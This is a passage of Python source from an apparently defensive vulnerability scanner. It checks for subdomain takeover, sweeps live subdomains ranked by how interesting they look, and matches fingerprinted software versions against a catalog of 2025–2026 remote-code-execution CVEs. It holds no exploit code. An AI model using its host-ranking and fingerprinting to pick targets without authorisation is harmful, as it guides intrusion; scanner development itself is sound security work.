    names = sorted(set([domain, f"www.{domain}"] + list(inv.get("subdomains") or [])))
    cap = _env_int("KUMO_TAKEOVER_MAX", 400, 0)
    names = names[:cap]
    results = []
    with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
        for res in ex.map(lambda n: _safe(_takeover_check, n), names):
            if res:
                results.append(res)
    results.extend(_ns_takeover(domain))
    order = {"vulnerable": 0, "unregistered": 1, "dangling": 2, "edge case": 3}
    results.sort(key=lambda r: (order.get(r["verdict"], 9), r["subdomain"]))
    findings = []
    for r in results:
        label = {"vulnerable": "Subdomain takeover", "unregistered": "Unregistered CNAME/NS target",
                 "dangling": "Dangling CNAME", "edge case": "Possible takeover (edge case)"}[r["verdict"]]
        findings.append({
            "name": f"{label}: {r['subdomain']}" + (f" ({r['service']})" if r.get("service") else ""),
            "severity": r["severity"], "url": f"http://{r['subdomain']}/",
            "detail": r["evidence"] + (". Needs a manual check: depends on the service's account settings."
                                       if r["verdict"] == "edge case" else "."),
            "confidence": "confirmed" if r["verdict"] in ("vulnerable", "unregistered") else "needs-review",
        })
    counts = {}
    for f in findings:
        counts[f["severity"]] = counts.get(f["severity"], 0) + 1
    return {"checked": len(names), "results": results, "findings": findings,
            "severity_counts": counts, "total_found": len(results),
            "fingerprints": len(_takeover_db()),
            "source": "can-i-take-over-xyz + Kumo CNAME map"}


def _safe(fn, *a):
    try:
        return fn(*a)
    except Exception:
        return None


# ═══════════════════════════════════════════════════════════════
# MODULE: LIVE SURFACE SWEEP
# ═══════════════════════════════════════════════════════════════
# The subdomain module finds names; this one scans the live ones. Forgotten
# dev, staging and admin hosts are where most real findings sit, while the
# deep modules otherwise only ever look at the apex domain.

_SURFACE_HINTS = ("admin", "dev", "staging", "stg", "test", "uat", "qa", "beta", "old",
                  "legacy", "internal", "api", "portal", "jenkins", "gitlab", "grafana",
                  "kibana", "vpn", "sso", "auth", "backup", "preprod", "demo", "cpanel")


def _surface_rank(row):
    h = row.get("http") or {}
    name = row["subdomain"].split(".")[0]
    score = 0
    if any(k in name for k in _SURFACE_HINTS):
        score += 5
    if h.get("status") in (200, 401, 403):
        score += 2
    t = (h.get("title") or "").lower()
    if any(k in t for k in ("login", "sign in", "admin", "dashboard", "index of", "welcome to")):
        score += 3
    if h.get("platforms"):
        score += 1
    return -score, row["subdomain"]


def scan_surface(domain):
    """Run the high-signal checks on the most interesting live subdomains."""
    inv = scan_subdomains(domain) or {}
    live = [r for r in (inv.get("resolved") or [])
            if r.get("alive") and (r.get("http") or {}).get("status")]
    cap = _env_int("KUMO_SURFACE_MAX", 12, 0)
    picked = sorted(live, key=_surface_rank)[:cap]

    def sweep(row):
        host = row["subdomain"]
        out = {"host": host, "http": row.get("http"), "findings": [], "cms": None}
        try:
            sigs = _catchall_baseline(host)
            home = None
            try:
                home = requests.get(f"{(row.get('http') or {}).get('scheme') or 'https'}://{host}/",
                                    timeout=6, verify=False, headers={"User-Agent": DEFAULT_UA})
            except Exception:
                pass
            brand = _site_brand(host, home)
            for f in _run_vuln_rules(host, sigs, brand=brand, severities=("critical", "high"),
                                     rules=_all_vuln_rules() + _two_shell_rules()):
                out["findings"].append(f)
        except Exception:
            pass
        try:
            c = scan_cms(host)
            if c.get("cms"):
                out["cms"] = f"{c.get('cms_name')} {c.get('version') or ''}".strip()
                out["findings"] += [f for f in c.get("findings", [])
                                    if f.get("severity") in ("critical", "high", "medium")]
        except Exception:
            pass
        return out

    hosts = []
    if picked:
        with concurrent.futures.ThreadPoolExecutor(max_workers=4) as ex:
            hosts = list(ex.map(sweep, picked))
    findings = []
    for h in hosts:
        for f in h["findings"]:
            g = dict(f)
            g["host"] = h["host"]
            g["name"] = f"[{h['host']}] {f.get('name')}"
            findings.append(g)
    counts = {}
    for f in findings:
        counts[f["severity"]] = counts.get(f["severity"], 0) + 1
    return {"live_total": len(live), "swept": len(hosts), "cap": cap,
            "hosts": hosts, "findings": findings, "severity_counts": counts,
            "total_found": len(findings),
            "note": ("No live subdomains to sweep." if not live else
                     f"Swept {len(hosts)} of {len(live)} live subdomains, most interesting first "
                     f"(set KUMO_SURFACE_MAX to change).")}



# ═══════════════════════════════════════════════════════════════
# 2SHELL MODULE: the "2Shell" family of 2025 and 2026
# ═══════════════════════════════════════════════════════════════
#
# React2Shell (December 2025) started the naming wave and 2026 brought about
# twenty more. This module is the one place Kumo checks them. Each entry is
# tested the strongest way the outside allows, and says which way it was:
#
#   probe        one benign request whose answer differs between vulnerable
#                and patched builds (React2Shell). Nothing is executed.
#   version      a version the server states about itself (a header, a meta
#                tag, an unauthenticated API), compared with the fixed release.
#                Distributions that backport fixes keep the old number, so
#                these findings say "confirm the package version".
#   fingerprint  only the product or runtime can be seen, not its version.
#                Reported as "verify", never as vulnerable.
#   not remote   needs local or physical access (USB2Shell) or an industrial
#                protocol (PLC2Shell). Listed so the coverage table is honest.
#
# Every check was run against a lab before it was added (kumo-tests/t_2shell*).

TWO_SHELL_CATALOG = [
    # id, name, CVEs, product, disclosed, CISA KEV date (None if not listed), how Kumo checks it
    ("plc2shell", "PLC2Shell", ["CVE-2026-127148"], "CODESYS Control runtime",
     "2026-12-02", None, "not remote"),
    ("vbulletin2shell", "vBulletin2Shell", ["CVE-2026-137330"], "vBulletin",
     "2026-12-01", None, "version"),
    ("usb2shell", "USB2Shell", ["CVE-2026-98232"], "Linux kernel (USB storage)",
     "2026-11-30", None, "not remote"),
    ("4http2shell", "4HTTP2Shell", ["GHSA-5x85-g4vc-gq53"], "Cacti",
     "2026-11-26", None, "version + guest check"),
    ("upload2shell", "Upload2Shell", ["CVE-2026-125396", "CVE-2026-65640"], "Ghostscript; WordPress core",
     "2026-11-21", None, "version (WordPress part)"),
    ("ruby2shell", "Ruby2Shell", ["CVE-2026-132825"], "Ruby (and GitLab, Mastodon, Discourse)",
     "2026-11-18", None, "version + fingerprint"),
    ("nginx2shell", "NGINX2Shell", ["CVE-2026-123007", "CVE-2026-123633", "CVE-2026-123634",
                                    "CVE-2026-121810", "CVE-2026-113425"], "nginx / OpenResty",
     "2026-11-18", None, "version + HTTP/2 check"),
    ("java2shell", "Java2Shell", ["CVE-2026-114938"], "OpenJDK (AVX-512 VBMI CPUs)",
     "2026-11-17", None, "fingerprint"),
    ("4everable2shell", "4EverAble2Shell", ["CVE-2026-90436"], "N-able N-central (Legacy API)",
     "2026-11-12", "2026-11-18", "version + Legacy API check"),
    ("able2shell", "Able2Shell", ["CVE-2026-125883", "CVE-2026-125881", "CVE-2026-125878",
                                  "CVE-2026-125879", "CVE-2026-125882", "CVE-2026-125880",
                                  "CVE-2026-91000"], "N-able N-central",
     "2026-11-09", None, "version"),
    ("node2shell", "Node2Shell / HTTP2Shell", ["CVE-2026-111497"],
     "Brotli in Node.js, Bun, .NET, Envoy, Istio", "2026-10-21", "2026-10-27", "fingerprint"),
    ("php2shell", "PHP2Shell", ["CVE-2026-109618", "CVE-2026-109619"], "PHP",
     "2026-10-20", "2026-10-26", "version"),
    ("plex2shell", "Plex2Shell", ["CVE-2026-96652", "CVE-2026-96654", "CVE-2026-96655",
                                  "CVE-2026-96656"], "Plex Media Server",
     "2026-10-16", "2026-10-20", "version"),
    ("comment2shell", "Comment2Shell", ["CVE-2026-93485"], "WordPress core",
     "2026-09-21", None, "version"),
    ("click2shell", "Click2Shell", ["GHSA-5qf7-2r5p-ppj8"], "WordPress core + theme",
     "2026-09-18", None, "version"),
    ("xss2shell", "XSS2Shell", ["CVE-2026-64638"], "WordPress core",
     "2026-08-06", None, "version"),
    ("kindarails2shell", "KindaRails2Shell", ["CVE-2026-66066"], "Rails Active Storage",
     "2026-07-29", None, "fingerprint"),
    ("wp2shell", "WP2Shell", ["CVE-2026-63030", "CVE-2026-60137"], "WordPress core",
     "2026-07-17", "2026-07-21", "version"),
    ("react2shell", "React2Shell", ["CVE-2025-55182"], "React Server Components / Next.js",
     "2025-12-03", "2025-12-05", "probe"),
    ("toolshell", "ToolShell", ["CVE-2025-53770", "CVE-2025-53771"], "SharePoint Server (on-prem)",
     "2025-07-19", "2025-07-20", "version"),
]

# The four rule-engine checks that belong to this family. They used to run
# inside the vulnerability scanner; they now run here, once, so the same flaw
# is not counted twice. The surface sweep still adds them for subdomains.
_TWO_SHELL_RULE_IDS = {"react2shell-rsc-flight", "nginx2root-http2", "vbulletin2shell-old",
                       "vbulletin2shell-patchlevel", "php2shell-unpatched-php"}


def _two_shell_rules():
    return [r for r in (VULN_RULES + VULN_RULES_URL_ONLY) if r["id"] in _TWO_SHELL_RULE_IDS]


def _v4(v):
    """'1.43.3.10861-e5521bd8c' -> (1, 43, 3, 10861). Four numeric parts, padded."""
    m = re.match(r'\s*v?(\d+)(?:\.(\d+))?(?:\.(\d+))?(?:\.(\d+))?', str(v or ""))
    if not m:
        return None
    return tuple(int(g) if g else 0 for g in m.groups())


def _v4lt(a, b):
    ta, tb = _v4(a), _v4(b)
    return ta is not None and tb is not None and ta < tb


def _2s_get(domain, path, timeout=8, allow_redirects=True, port=None, scheme=None, headers=None):
    """GET over https then http (or one given scheme), optionally on a port."""
    if not HAS_REQUESTS:
        return None
    host = f"{domain.split(':')[0]}:{port}" if port else domain
    h = dict(_CMS_UA)
    if headers:
        h.update(headers)
    for sch in ([scheme] if scheme else ["https", "http"]):
        try:
            return requests.get(f"{sch}://{host}{path}", headers=h, timeout=timeout,
                                verify=False, allow_redirects=allow_redirects)
        except Exception:
            continue
    return None


def _2s_text(r, limit=300000):
    if r is None:
        return ""
    try:
        return (r.text or "")[:limit]
    except Exception:
        return ""


def _2shell_fingerprint(home):
    """
    What the homepage says about the stack, without extra requests.

    Returns {key: evidence}. Only strong, specific signals are used: a header
    a product sets, a cookie name it owns, a path it serves assets from.
    """
    fp = {}
    if home is None:
        return fp
    H = {k.lower(): str(v) for k, v in home.headers.items()}
    for prev in getattr(home, "history", []) or []:
        for k, v in prev.headers.items():
            H.setdefault(k.lower(), str(v))
    server, powered = H.get("server", ""), H.get("x-powered-by", "")
    cookies = H.get("set-cookie", "")
    body = _2s_text(home)

    m = re.search(r'\bnginx/(\d+\.\d+\.\d+)', server, re.I)
    if m:
        fp["nginx"] = m.group(1)
    m = re.search(r'\bopenresty/(\d+(?:\.\d+){1,3})', server, re.I)
    if m:
        fp["openresty"] = m.group(1)
    m = re.search(r'PHP/(\d+\.\d+(?:\.\d+)?)', f"{powered} {server}")
    if m:
        fp["php"] = m.group(1)

    # Microsoft stack
    m = re.search(r'Microsoft-IIS/(\d+\.\d+)', server)
    if m:
        fp["iis"] = m.group(1)
    if "microsoft-httpapi" in server.lower():
        fp["httpapi"] = server
    classic = []
    if H.get("x-aspnet-version"):
        classic.append(f"X-AspNet-Version: {H['x-aspnet-version']}")
        fp["clr"] = H["x-aspnet-version"]
    if H.get("x-aspnetmvc-version"):
        classic.append(f"X-AspNetMvc-Version: {H['x-aspnetmvc-version']}")
    if re.search(r'ASP\.NET_SessionId=', cookies, re.I):
        classic.append("ASP.NET_SessionId cookie")
    if re.search(r'\.ASPXAUTH|\.ASPXFORMSAUTH|\.ASPXANONYMOUS', cookies, re.I):
        classic.append("forms-auth cookie")
    if re.search(r'name=["\']__VIEWSTATE["\']', body):
        classic.append("__VIEWSTATE (Web Forms)")
    if re.search(r'(?:Web|Script)Resource\.axd\?', body):
        classic.append("WebResource.axd / ScriptResource.axd")
    if re.search(r'(?:href|action|src)=["\'][^"\']*\.(?:aspx|asmx|ashx)(?:[?"\'#])', body, re.I):
        classic.append(".aspx / .asmx / .ashx links")
    if classic:
        fp["aspnet_classic"] = classic
    if "kestrel" in server.lower() or re.search(r'\.AspNetCore\.', cookies):
        fp["aspnet_core"] = server or ".AspNetCore cookie"
    if "asp.net" in powered.lower():
        fp["powered_aspnet"] = powered
    sp = H.get("microsoftsharepointteamservices")
    if sp:
        fp["sharepoint"] = sp
    elif H.get("sprequestguid") or re.search(r'/_layouts/1[56]/', body):
        fp["sharepoint_hint"] = True

    # JavaScript runtimes and proxies that bundle Brotli (Node2Shell)
    node = []
    if re.search(r'\b(Express|Next\.js|Nuxt|Sails|Koa|Hono|Fastify)\b', powered):
        node.append(f"X-Powered-By: {powered}")
    if any(k.startswith("x-nextjs") for k in H) or "/_next/static/" in body:
        node.append("Next.js")
        fp["next"] = True
    if "window.__NUXT__" in body or "/_nuxt/" in body:
        node.append("Nuxt")
    if re.search(r'^\s*bun\b', server, re.I):
        node.append(f"Server: {server}")
    if node:
        fp["node"] = node
    if re.search(r'\b(istio-)?envoy\b', server, re.I) or "x-envoy-upstream-service-time" in H:
        fp["envoy"] = server or "x-envoy header"

    # Ruby / Rails
    ruby = []
    m = re.search(r'WEBrick/[\d.]+ \(Ruby/(\d+\.\d+\.\d+)', server)
    if m:
        fp["ruby_version"] = m.group(1)
        ruby.append(f"WEBrick reports Ruby {m.group(1)}")
    if re.search(r'\b(Puma|Phusion[_ ]Passenger|thin|Unicorn|Falcon)\b', f"{server} {powered}", re.I):
        ruby.append(f"Server: {server or powered}")
    if "x-runtime" in H:
        ruby.append("X-Runtime header (Rack)")
    if re.search(r'<meta[^>]+name=["\']csrf-param["\'][^>]+content=["\']authenticity_token', body):
        ruby.append("Rails csrf-param meta")
        fp["rails"] = True
    if ruby:
        fp["ruby"] = ruby
    if "/rails/active_storage/" in body:
        fp["active_storage"] = True
        fp["rails"] = True
    if re.search(r'id=["\']mastodon["\']|content=["\']Mastodon["\']|mastodon', body, re.I):
        fp["mastodon_hint"] = True
    if re.search(r'gon\.gitlab_url|content=["\']GitLab["\']', body):
        fp["gitlab"] = True
    m = re.search(r'<meta[^>]+name=["\']generator["\'][^>]+content=["\']Discourse\s+([\d.]+)', body)
    if m:
        fp["discourse"] = m.group(1)

    # Java
    java = []
    if re.search(r'JSESSIONID=', cookies):
        java.append("JSESSIONID cookie")
    if re.search(r'Apache-Coyote|Jetty|WildFly|JBoss|GlassFish|WebLogic|Tomcat|Undertow',
                 f"{server} {powered}", re.I):
        java.append(f"Server: {server or powered}")
    if re.search(r'\b(Servlet|JSP|JSF)/', powered):
        java.append(f"X-Powered-By: {powered}")
    if java:
        fp["java"] = java
    if re.search(r'plex', body, re.I):
        fp["plex_hint"] = True
    return fp


# ── NemesIIS (CVE-2026-142748) ────────────────────────────────────────
# Pre-auth RCE in classic ASP.NET on .NET Framework, served by IIS. CVSS 9.8,
# exploited in the wild, fixed on 2026-12-08 and added to CISA KEV on
# 2026-12-09. ASP.NET Core / .NET 5+ is not affected. There is no safe public
# detection, so Kumo does what the outside allows: confirm classic ASP.NET and,
# when the server's error page gives it away (a missing .aspx answered with the
# default "Server Error" page), read the exact System.Web build and compare it
# with the fixed builds.
_NEMESIIS_FIXED = [
    # (major, minor, build range lo, hi, fixed build, label)
    (4, 8, 4000, 4999, 4813, ".NET Framework 4.8 (fixed in 4.8.4813.0)"),
    (4, 8, 9000, 9999, 9366, ".NET Framework 4.8.1 (fixed in 4.8.9366.0)"),
    (4, 8, 10000, 10999, 10011, ".NET Framework 4.8.1 on Windows 11 26H2 (fixed in 4.8.10011.0)"),
    (4, 7, 0, 99999, 4152, ".NET Framework 4.6.2 to 4.7.2 (fixed in 4.7.4152.0)"),
]


def _nemesiis_eval(aspnet_version):
    """
    Map an ASP.NET (System.Web) build to vulnerable / patched / verify.
    Returns (status, detail).
    """
    t = _v4(aspnet_version)
    if not t:
        return "verify", "Couldn't read the ASP.NET build."
    if t[:2] == (2, 0):
        build = t[3]
        if build < 8990:
            return "vulnerable", (f"ASP.NET {aspnet_version} (.NET Framework 3.5) is older than every "
                                  f"fixed build (2.0.50727.8990 / 9077 / 9192, depending on Windows).")
        if build < 9192:
            return "verify", (f"ASP.NET {aspnet_version} (.NET Framework 3.5): the fixed build depends on "
                              f"the Windows version (8990, 9077 or 9192). Check the December 2026 update.")
        return "patched", f"ASP.NET {aspnet_version} is at or above the newest 3.5 fixed build."
    for major, minor, lo, hi, fixed, label in _NEMESIIS_FIXED:
        if t[0] == major and t[1] == minor and lo <= t[2] <= hi:
            if t[2] < fixed:
                return "vulnerable", f"ASP.NET {aspnet_version} is below the fix for {label}."
            return "patched", f"ASP.NET {aspnet_version} carries the fix for {label}."
    if t[0] == 4 and t[1] < 7:
        return "vulnerable", (f"ASP.NET {aspnet_version} is a .NET Framework 4.6.1 or older build, "
                              f"which is out of support and gets no fix. Move to 4.8 or 4.8.1.")
    return "verify", f"ASP.NET {aspnet_version}: build not in the known fixed list."


def _aspnet_error_probe(domain):
    """
    Ask for a .aspx page that cannot exist. Classic ASP.NET answers in one of
    two recognisable ways: the default error page ("Server Error in '/'
    Application", with a "Version Information" footer that names the exact
    ASP.NET build), or a customErrors redirect carrying ?aspxerrorpath=. IIS
    without ASP.NET answers with its own static 404. Nothing else is sent.
    """
    import uuid as _uuid
    path = f"/kumo-{_uuid.uuid4().hex[:10]}.aspx"
    r = _2s_get(domain, path, timeout=8, allow_redirects=False)
    out = {"path": path, "classic": False, "aspnet_version": None, "clr": None, "evidence": None}
    if r is None:
        return out
    loc = r.headers.get("Location", "") or ""
    if "aspxerrorpath=" in loc.lower():
        out.update(classic=True, evidence=f"customErrors redirect ({loc[:80]})")
        return out
    txt = _2s_text(r, 120000)
    m = re.search(r'ASP\.NET Version:\s*([\d.]+)', txt)
    if m:
        out.update(classic=True, aspnet_version=m.group(1), evidence="default ASP.NET error page")
        c = re.search(r'Microsoft \.NET Framework Version:\s*([\d.]+)', txt)
        if c:
            out["clr"] = c.group(1)
        return out
    if re.search(r"Server Error in '/[^']*' Application", txt):
        out.update(classic=True, evidence="ASP.NET error page (version hidden)")
    return out


# ── WordPress core: five 2Shell entries ───────────────────────────────
# Each security release bumps every supported branch by one. The 6.8 branch
# fix for Comment2Shell and Click2Shell (released 2026-09-17) is not named in
# the advisories; 6.8.9 follows from that pattern (6.8.7 on 2026-08-06, 6.8.8
# on 2026-08-12), and the finding says it is inferred.
_WP_TWO_SHELL = [
    {"entry": "xss2shell", "name": "XSS2Shell: WordPress login-screen XSS to RCE (CVE-2026-64638)",
     "cve": "CVE-2026-64638", "severity": "high", "min": "4.7", "max": "7.0.2",
     "fixed": {"7.0": "7.0.3", "6.9": "6.9.6", "6.8": "6.8.7", "4.7": "4.7.34"}, "date": "2026-08-06",
     "how": ("The login-screen XSS needs no account; code execution needs a logged-in administrator to "
             "open the attacker's page. Public PoC; Imperva saw automated activity on 11,000+ sites.")},
    {"entry": "upload2shell", "name": "Upload2Shell: WordPress + Ghostscript upload RCE (CVE-2026-65640)",
     "cve": "CVE-2026-65640", "severity": "medium", "min": "4.7", "max": "7.0.3",
     "fixed": {"7.0": "7.0.4", "6.9": "6.9.7", "6.8": "6.8.8", "4.7": "4.7.35"}, "date": "2026-08-12",
     "how": ("Needs an account that can upload (Author or higher) and a server that runs Imagick with "
             "Ghostscript older than 10.08.0 (CVE-2026-125396). Check the Ghostscript package too.")},
    {"entry": "comment2shell", "name": "Comment2Shell: WordPress comment XSS to RCE (CVE-2026-93485)",
     "cve": "CVE-2026-93485", "severity": "high", "min": "4.7", "max": "7.1.0",
     "fixed": {"7.1": "7.1.1", "7.0": "7.0.5", "6.9": "6.9.8", "6.8": "6.8.9", "4.7": "4.7.36"},
     "inferred": {"6.8"}, "date": "2026-09-17",
     "how": ("A guest comment runs script when an administrator views it, on block themes or classic "
             "themes that render blocks. Public PoC.")},
    {"entry": "click2shell", "name": "Click2Shell: WordPress theme-preview chain (GHSA-5qf7-2r5p-ppj8)",
     "cve": None, "ghsa": "GHSA-5qf7-2r5p-ppj8", "severity": "medium", "min": "4.8", "max": "7.1.0",
     "fixed": {"7.1": "7.1.1", "7.0": "7.0.5", "6.9": "6.9.8", "6.8": "6.8.9", "4.8": "4.8.31"},
     "inferred": {"6.8"}, "date": "2026-09-17",
     "how": ("An administrator has to open a crafted link; code execution comes from a vulnerable "
             "catalog theme (Mobile Repair Zone 2.5.4 and 40+ others). Public PoC.")},
]


def _wp_two_shell_checks(version, findings, coverage=None):
    """WordPress core 2Shell entries, by version. Adds findings; fills coverage."""
    cov = coverage if coverage is not None else {}
    if not version or _vcmp(version, "4.0") is None:
        return
    v = version
    branch = ".".join(v.split(".")[:2])

    # WP2Shell keeps its existing, lab-tested logic
    before = len(findings)
    _wordpress_kev_checks(v, findings)
    for f in findings[before:]:
        f.setdefault("entry", "wp2shell")
    cov["wp2shell"] = ("vulnerable", f"WordPress {v}") if len(findings) > before else \
        ("not_vulnerable", f"WordPress {v} is outside 6.8.0-6.8.5 / 6.9.0-6.9.4 / 7.0.0-7.0.1")

    for e in _WP_TWO_SHELL:
        in_range = _vcmp(v, e["min"]) >= 0 and _vcmp(v, e["max"]) <= 0
        fixed = e["fixed"].get(branch)
        if not in_range and not (fixed and _vcmp(v, fixed) < 0 and _vcmp(v, e["min"]) >= 0):
            cov[e["entry"]] = ("not_vulnerable", f"WordPress {v} is outside {e['min']}-{e['max']}")
            continue
        ref = e.get("cve") or e.get("ghsa")
        if fixed:
            if _vcmp(v, fixed) >= 0:
                cov[e["entry"]] = ("not_vulnerable", f"WordPress {v} carries the fix ({fixed})")
                continue
            note = (" (6.8 branch fix inferred from WordPress's one-release-per-branch pattern)"
                    if branch in e.get("inferred", ()) else "")
            f = {"name": e["name"], "severity": e["severity"], "path": "/", "entry": e["entry"],
                 "detail": (f"WordPress {v} is affected. Fixed in {fixed} on this branch{note}; "
                            f"newest: 7.1.5 / 7.0.9 / 6.9.12 / 6.8.13. {e['how']}"),
                 "confidence": "version-inference"}
            cov[e["entry"]] = ("vulnerable", f"WordPress {v} < {fixed}")
        else:
            sev = {"high": "medium", "medium": "low"}.get(e["severity"], "low")
            f = {"name": e["name"], "severity": sev, "path": "/", "entry": e["entry"],
                 "detail": (f"WordPress {v} is in the affected range ({e['min']}-{e['max']}). Its "
                            f"branch got a security release on {e['date']}; the version shown "
                            f"predates or equals it, so confirm the branch release is installed. "
                            f"{e['how']}"),
                 "confidence": "version-inference"}
            cov[e["entry"]] = ("verify", f"WordPress {v}: branch {branch} fix number not published")
        if ref and ref.startswith("CVE-"):
            f["cve"] = ref
        elif ref:
            f["advisory"] = ref
        findings.append(f)


# ── N-able N-central: Able2Shell and 4EverAble2Shell ──────────────────
def _ncentral_check(domain):
    """
    The login page states the console build (ncentralVersion). HF2
    (2026.4.1.26) fixes Able2Shell; HF3 (2026.4.1.39) removes the Legacy API
    that 4EverAble2Shell goes through; HF4 (2026.4.1.40) replaces both.
    The Legacy API endpoints are fetched for their WSDL only.
    """
    out = {"detected": False, "version": None, "legacy_api": []}
    r = _2s_get(domain, "/login", timeout=8)
    txt = _2s_text(r, 200000)
    m = re.search(r"ncentralVersion[\"']?\s*[:=]\s*[\"']?(\d+(?:\.\d+)+)", txt)
    if m:
        out.update(detected=True, version=m.group(1))
    elif re.search(r"<title>[^<]*N-central", txt, re.I) or "N-able N-central" in txt:
        out["detected"] = True
    if not out["detected"]:
        return out
    for path in ("/dms2/services2/ServerEI2?wsdl", "/dms/services/ServerEI?wsdl"):
        rr = _2s_get(domain, path, timeout=8)
        t = _2s_text(rr, 50000)
        if rr is not None and rr.status_code == 200 and "definitions" in t and "ServerEI" in t:
            out["legacy_api"].append(path.split("?")[0])
    return out


# ── Plex Media Server: Plex2Shell ──────────────────────────────────────
def _plex_check(domain, hint=False):
    """/identity is unauthenticated and states the server version."""
    targets = [(32400, "http"), (32400, "https")]
    if hint or domain.split(".")[0].lower().startswith("plex"):
        targets += [(None, "https"), (None, "http")]
    for port, scheme in targets:
        r = _2s_get(domain, "/identity", timeout=5, port=port, scheme=scheme)
        txt = _2s_text(r, 5000)
        m = re.search(r'<MediaContainer\b[^>]*\bmachineIdentifier="[^"]+"[^>]*\bversion="([^"]+)"', txt) or \
            re.search(r'<MediaContainer\b[^>]*\bversion="([^"]+)"[^>]*\bmachineIdentifier="', txt)
        if m:
            where = f"{scheme}://{domain.split(':')[0] + ':' + str(port) if port else domain}/identity"
            return {"version": m.group(1), "url": where}
    return None


# ── Cacti: 4HTTP2Shell ─────────────────────────────────────────────────
_CACTI_VERSION_RE = re.compile(r'Version\s+(\d+\.\d+\.\d+(?:\.\d+)?)\s*\|\s*\(c\)\s*\d{4}', re.I)


def _cacti_check(domain, home_text=""):
    """
    The login page footer states the version. With the guest account on,
    graph_view.php answers without a login form: that is the unauthenticated
    entry point of the chain.
    """
    bases = ["/cacti/", "/"]
    for base in bases:
        txt = home_text if base == "/" and home_text else _2s_text(_2s_get(domain, base, timeout=8), 200000)
        if not re.search(r'Login to Cacti|The Cacti Group|cactiLogin|name=["\']login_password', txt):
            continue
        if "Cacti" not in txt:
            continue
        m = _CACTI_VERSION_RE.search(txt)
        out = {"base": base, "version": m.group(1) if m else None, "guest": False}
        g = _2s_get(domain, base + "graph_view.php", timeout=8, allow_redirects=False)
        gt = _2s_text(g, 200000)
        if g is not None and g.status_code == 200 and "Cacti" in gt and \
                "login_password" not in gt and re.search(r'graph_view\.php\?action=|id=["\']graphs', gt):
            out["guest"] = True
        return out
    return None


# ── Mastodon: Ruby2Shell ───────────────────────────────────────────────
def _mastodon_version(domain):
    r = _2s_get(domain, "/api/v1/instance", timeout=8)
    if r is None or r.status_code != 200:
        return None
    try:
        j = r.json()
    except Exception:
        return None
    if isinstance(j, dict) and j.get("uri") and isinstance(j.get("version"), str):
        return j["version"]
    return None


def _ruby_eval(v):
    """Ruby2Shell: fixed in 3.3.14, 3.4.13, 4.0.10; 2.4-3.2 are end of life."""
    if _vcmp(v, "2.4.0") is None or _vcmp(v, "2.4.0") < 0:
        return None
    fixed = {"3.3": "3.3.14", "3.4": "3.4.13", "4.0": "4.0.10"}
    br = ".".join(v.split(".")[:2])
    if br in fixed:
        return f"below {fixed[br]}" if _vcmp(v, fixed[br]) < 0 else None
    if _vcmp(v, "3.3.0") < 0:
        return "an end-of-life branch (2.4 to 3.2) with no upstream fix"
    return None


# ── SharePoint: ToolShell ──────────────────────────────────────────────
_TOOLSHELL_FIXED = {"2016": (5513, 1001, "16.0.5513.1001 (KB5002760)"),
                    "2019": (10417, 20037, "16.0.10417.20037 (KB5002754)"),
                    "SE": (18526, 20508, "16.0.18526.20508 (KB5002768)")}


def _toolshell_eval(raw):
    """
    The MicrosoftSharePointTeamServices header (or _vti_pvt/service.cnf)
    gives the farm build, e.g. 16.0.0.10417. Returns (status, product, detail).
    """
    t = _v4(raw)
    if not t:
        return "verify", "SharePoint", f"Unreadable build: {raw}"
    if t[0] in (14, 15):
        prod = "SharePoint 2010" if t[0] == 14 else "SharePoint 2013"
        return "vulnerable", prod, (f"{prod} (build {raw}) is out of support and gets no security "
                                    f"updates, ToolShell included. Take it off the internet.")
    if t[0] != 16:
        return "verify", "SharePoint", f"Unexpected build {raw}"
    build, minor = (t[3], None) if t[2] == 0 else (t[2], t[3])
    prod = "2016" if build < 10000 else ("2019" if build < 14000 else "SE")
    fb, fminor, label = _TOOLSHELL_FIXED[prod]
    name = f"SharePoint {'Subscription Edition' if prod == 'SE' else prod}"
    if build < fb:
        return "vulnerable", name, f"{name} build {raw} is older than the ToolShell fix {label}."
    if build == fb and (minor is None or minor < fminor):
        return "verify", name, (f"{name} build {raw} is on the fix's base build; the header doesn't show "
                                f"the update level. Confirm {label} or later.")
    return "patched", name, f"{name} build {raw} is at or past {label}."


def _iis_december_checks(domain):
    """
    NemesIIS (CVE-2026-142748) and iis2bleed (CVE-2026-145705), both fixed by
    the 2026-12-08 Windows / .NET Framework update. Part of the vuln scanner.

    NemesIIS reads the exact ASP.NET build from the default error page when the
    server shows it, otherwise reports the classic ASP.NET fingerprint as
    "verify". ASP.NET Core / .NET 5+ is not affected.
    """
    home = _2s_get(domain, "/")
    if home is None:
        return []
    fp = _2shell_fingerprint(home)
    base = re.match(r"^https?://[^/]+", getattr(home, "url", "") or "")
    base = base.group(0) if base else f"https://{domain}"
    findings = []

    def add(rule_id, name, severity, description, cve, path="/", confidence="version-inference"):
        findings.append({"name": name, "severity": severity, "path": path, "url": base + path,
                         "description": description, "source": "recent_cve", "cve": cve,
                         "rule_id": rule_id, "confidence": confidence})

    ax = {}
    if any(k in fp for k in ("iis", "httpapi", "aspnet_classic", "powered_aspnet")):
        try:
            ax = _aspnet_error_probe(domain) or {}
        except Exception:
            ax = {}
    classic = list(fp.get("aspnet_classic") or [])
    if ax.get("classic"):
        classic.append(ax.get("evidence"))
    iis = fp.get("iis")
    if classic and fp.get("aspnet_core") and not ax.get("classic") and not fp.get("clr"):
        classic = []          # an ASP.NET Core app that happens to use .aspx-looking links
    if classic:
        av = ax.get("aspnet_version")
        status, why = _nemesiis_eval(av) if av else ("verify", "The ASP.NET build isn't visible.")
        sig = "; ".join(dict.fromkeys(x for x in classic if x))
        if status == "vulnerable":
            add("nemesiis", "NemesIIS: classic ASP.NET build predates the December 2026 fix (CVE-2026-142748)",
                "critical", (f"{why} Classic ASP.NET on IIS{' ' + iis if iis else ''} ({sig}). NemesIIS is a "
                             f"pre-auth RCE (CVSS 9.8), exploited in the wild and on CISA KEV since 2026-12-09. "
                             f"Install the 2026-12-08 .NET Framework update and recycle the app pools."),
                "CVE-2026-142748", path=ax.get("path") or "/")
        elif status == "verify":
            add("nemesiis", "NemesIIS: classic ASP.NET on IIS, December 2026 patch must be verified",
                "high", (f"Classic ASP.NET is running ({sig}). {why} NemesIIS (CVE-2026-142748) is a pre-auth "
                         f"RCE in ASP.NET on .NET Framework, exploited in the wild, CISA KEV 2026-12-09. Fixed "
                         f"builds: 4.8 → 4.8.4813.0, 4.8.1 → 4.8.9366.0, 4.6.2-4.7.2 → 4.7.4152.0, 3.5 → "
                         f"2.0.50727.8990/9077/9192. ASP.NET Core / .NET 5+ is not affected."),
                "CVE-2026-142748", confidence="fingerprint")
